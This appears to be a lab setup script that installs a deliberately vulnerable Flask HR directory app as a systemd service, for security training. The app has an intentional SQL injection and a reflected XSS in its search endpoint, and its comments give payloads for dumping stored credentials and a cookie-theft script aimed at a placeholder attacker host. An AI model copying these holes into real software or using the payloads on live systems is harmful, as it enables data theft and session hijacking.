#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — HR Employee Directory
# Set      : Apache Tomcat Set
# Port     : 5000  (Tomcat occupies 8080)
# Service  : hr-directory.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] SQL Injection
#     Endpoint : GET /search?q=
#     Vector   : Search query interpolated directly into SQLite query via f-string.
#                Allows UNION-based data extraction and boolean blind attacks.
#     PoC      : /search?q=' UNION SELECT 1,sqlite_version(),3,4,5--
#                /search?q=' OR '1'='1       (dump all records)
#                /search?q=' AND 1=2 UNION SELECT 1,name,sql,4,5 FROM sqlite_master--
#
#   [Client-Side] Reflected XSS
#     Endpoint : GET /search?q=
#     Vector   : Same parameter is also interpolated into an f-string heading
#                before Jinja2 processes the template — autoescaping never applies.
#     PoC      : /search?q=<script>document.location='http://attacker/?c='+document.cookie</script>
# =============================================================================

set -euo pipefail

APP_NAME="hr-directory"
APP_PORT=5000
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask 

mkdir -p "${APP_DIR}/data"

cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""HR Employee Directory — Internal Human Resources Portal"""

import os, sqlite3
from flask import Flask, request, render_template_string, g
from markupsafe import Markup

app      = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'directory.db')

def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db

@app.teardown_appcontext
def close_db(e): getattr(g, '_db', None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS employees (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        name TEXT, department TEXT, email TEXT,
        phone TEXT, extension TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT, password TEXT, role TEXT)''')
    if c.execute('SELECT COUNT(*) FROM employees').fetchone()[0] == 0:
        c.executemany('INSERT INTO employees(name,department,email,phone,extension) VALUES(?,?,?,?,?)', [
            ('James Mitchell',   'IT Operations',  'j.mitchell@corp.local',  '+1-555-0101','x301'),
            ('Sarah Holt',       'HR',             's.holt@corp.local',      '+1-555-0102','x210'),
            ('Daniel Okafor',    'Finance',        'd.okafor@corp.local',    '+1-555-0103','x415'),
            ('Rachel Kim',       'Engineering',    'r.kim@corp.local',       '+1-555-0104','x502'),
            ('Tom Bradley',      'Security',       't.bradley@corp.local',   '+1-555-0105','x601'),
            ('Lisa Warren',      'Legal',          'l.warren@corp.local',    '+1-555-0106','x700'),
            ('Marcus Lee',       'IT Operations',  'm.lee@corp.local',       '+1-555-0107','x302'),
            ('Claire Jensen',    'Management',     'c.jensen@corp.local',    '+1-555-0108','x101'),
        ])
    if c.execute('SELECT COUNT(*) FROM users').fetchone()[0] == 0:
        c.executemany('INSERT INTO users(username,password,role) VALUES(?,?,?)', [
            ('admin','P@ssw0rd123','administrator'),
            ('hrmanager','Hr2024!','hr_manager'),
            ('svc_backup','Backup$vc99','service_account'),
        ])
    c.commit(); c.close()

ACC = '#059669'  # green accent

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>HR Employee Directory | Corp Internal</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#0a1628;color:#e2e8f0;min-height:100vh}
.top{background:#112240;padding:12px 24px;display:flex;align-items:center;
      justify-content:space-between;border-bottom:2px solid {acc}}
.top h1{font-size:17px;color:{acc};letter-spacing:1px}
.top span{font-size:12px;color:#4a5568}
nav{background:#112240;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #1e3a5f}
nav a{color:#8eadc8;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:{acc};color:#fff}
.wrap{padding:22px;max-width:1100px;margin:0 auto}
.card{background:#112240;border:1px solid #1e3a5f;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:{acc};margin-bottom:11px;border-bottom:1px solid #1e3a5f;padding-bottom:7px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#0a1628;padding:7px 9px;text-align:left;color:#8eadc8}
td{padding:6px 9px;border-bottom:1px solid #1e3a5f}
tr:hover td{background:#0a1628}
input,select{background:#0a1628;color:#e2e8f0;border:1px solid #1e3a5f;
  padding:7px;border-radius:4px;font-size:13px;margin-top:3px}
button{background:{acc};color:#fff;border:none;padding:7px 16px;
        border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
label{font-size:12px;color:#8eadc8;display:block;margin-top:10px}
.err{color:#f87171;font-size:12px;margin-top:6px;padding:6px;
      background:#1a0a0a;border-radius:3px}
.footer{text-align:center;padding:14px;color:#1e3a5f;font-size:11px;
         border-top:1px solid #1e3a5f;margin-top:18px}
</style></head><body>
<div class="top"><h1>&#9632; HR Employee Directory</h1>
<span>Corp Internal &bull; Human Resources &bull; Confidential</span></div>
<nav><a href="/">Directory</a><a href="/search">Search</a><a href="/org">Org Chart</a></nav>
<div class="wrap">BODY</div>
<div class="footer">HR Employee Directory &mdash; Internal Use Only &mdash;
Unauthorised Access Prohibited</div></body></html>'''.replace('{acc}', ACC)

def render(body): return BASE.replace('BODY', body)

@app.route('/')
def index():
    emps = get_db().execute('SELECT * FROM employees ORDER BY department,name').fetchall()
    rows = ''.join(
        f'<tr><td>{e["id"]}</td><td>{e["name"]}</td><td>{e["department"]}</td>'
        f'<td>{e["email"]}</td><td>{e["extension"]}</td></tr>'
        for e in emps
    )
    body = f'''<div class="card"><h2>All Employees ({len(emps)})</h2>
    <table><tr><th>#</th><th>Name</th><th>Department</th><th>Email</th><th>Ext</th></tr>
    {rows}</table></div>'''
    return render(body)

@app.route('/search')
def search():
    q      = request.args.get('q', '')
    results = []
    error   = None

    if q:
        # ----------------------------------------------------------------
        # VULNERABILITY 1: SQL Injection
        # 'q' is concatenated directly into the SQL query via f-string.
        # There is no parameterisation, escaping, or input validation.
        # PoC payloads:
        #   ?q=' OR '1'='1            → dumps all employee records
        #   ?q=' UNION SELECT 1,sqlite_version(),3,4,5--  → leaks DB version
        #   ?q=' UNION SELECT 1,username,password,role,5 FROM users--
        #   ?q=' AND 1=2 UNION SELECT 1,name,sql,4,5 FROM sqlite_master--
        # ----------------------------------------------------------------
        try:
            results = get_db().execute(
                f"SELECT id,name,department,email,extension FROM employees "
                f"WHERE name LIKE '%{q}%' OR department LIKE '%{q}%'"
            ).fetchall()
        except Exception as ex:
            # Error message also disclosed — reveals table structure details
            error = str(ex)

    rows = ''.join(
        f'<tr><td>{r[0]}</td><td>{r[1]}</td><td>{r[2]}</td>'
        f'<td>{r[3]}</td><td>{r[4]}</td></tr>'
        for r in results
    ) if results else ''

    err_html = f'<div class="err">Query error: {error}</div>' if error else ''

    # ----------------------------------------------------------------
    # VULNERABILITY 2: Reflected XSS
    # 'q' is embedded in the f-string heading before render_template_string
    # processes it. Jinja2 autoescaping is never invoked on this value.
    # PoC: /search?q=<script>fetch('http://attacker/?c='+document.cookie)</script>
    # ----------------------------------------------------------------
    body = f'''
    <div class="card">
      <h2>Employee Search</h2>
      <form method="GET" action="/search">
        <label>Search by name or department</label>
        <input type="text" name="q" value="{q}" placeholder="e.g. Mitchell or Finance">
        <button type="submit">Search</button>
      </form>
      {err_html}
    </div>
    <div class="card">
      <h2>Results — Showing results for: {q}</h2>
      <table><tr><th>#</th><th>Name</th><th>Dept</th><th>Email</th><th>Ext</th></tr>
      {rows if rows else '<tr><td colspan="5" style="color:#4a5568">No matching employees found.</td></tr>'}
      </table>
    </div>'''
    return render(body)

@app.route('/org')
def org():
    depts = get_db().execute(
        'SELECT department, COUNT(*) as cnt FROM employees GROUP BY department ORDER BY cnt DESC'
    ).fetchall()
    rows = ''.join(
        f'<tr><td>{d["department"]}</td><td>{d["cnt"]}</td></tr>'
        for d in depts
    )
    body = f'''<div class="card"><h2>Organisational Structure</h2>
    <table><tr><th>Department</th><th>Headcount</th></tr>{rows}</table></div>'''
    return render(body)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=5000, debug=False)
PYAPP

# Init DB
python3 << 'INIT'
import sqlite3, os
DB = '/opt/hr-directory/data/directory.db'
os.makedirs(os.path.dirname(DB), exist_ok=True)
c = sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS employees(id INTEGER PRIMARY KEY AUTOINCREMENT,
name TEXT,department TEXT,email TEXT,phone TEXT,extension TEXT)''')
c.execute('''CREATE TABLE IF NOT EXISTS users(id INTEGER PRIMARY KEY AUTOINCREMENT,
username TEXT,password TEXT,role TEXT)''')
if c.execute('SELECT COUNT(*) FROM employees').fetchone()[0]==0:
    c.executemany('INSERT INTO employees(name,department,email,phone,extension) VALUES(?,?,?,?,?)',[
        ('James Mitchell','IT Operations','j.mitchell@corp.local','+1-555-0101','x301'),
        ('Sarah Holt','HR','s.holt@corp.local','+1-555-0102','x210'),
        ('Daniel Okafor','Finance','d.okafor@corp.local','+1-555-0103','x415'),
        ('Rachel Kim','Engineering','r.kim@corp.local','+1-555-0104','x502'),
        ('Tom Bradley','Security','t.bradley@corp.local','+1-555-0105','x601'),
        ('Lisa Warren','Legal','l.warren@corp.local','+1-555-0106','x700'),
        ('Marcus Lee','IT Operations','m.lee@corp.local','+1-555-0107','x302'),
        ('Claire Jensen','Management','c.jensen@corp.local','+1-555-0108','x101')])
if c.execute('SELECT COUNT(*) FROM users').fetchone()[0]==0:
    c.executemany('INSERT INTO users(username,password,role) VALUES(?,?,?)',[
        ('admin','P@ssw0rd123','administrator'),
        ('hrmanager','Hr2024!','hr_manager'),
        ('svc_backup','Backup$vc99','service_account')])
c.commit(); c.close(); print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"
chown -R root:root "${APP_DIR}"

cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=HR Employee Directory Portal
After=network.target

[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5

[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2

systemctl is-active --quiet "${APP_NAME}.service" && \
    echo -e "\n======================================================\n  SERVICE NAME : ${APP_NAME}.service\n  PORT         : ${APP_PORT}\n  STATUS       : $(systemctl is-active ${APP_NAME}.service)\n======================================================" || \
    { journalctl -u "${APP_NAME}.service" -n 15 --no-pager; exit 1; }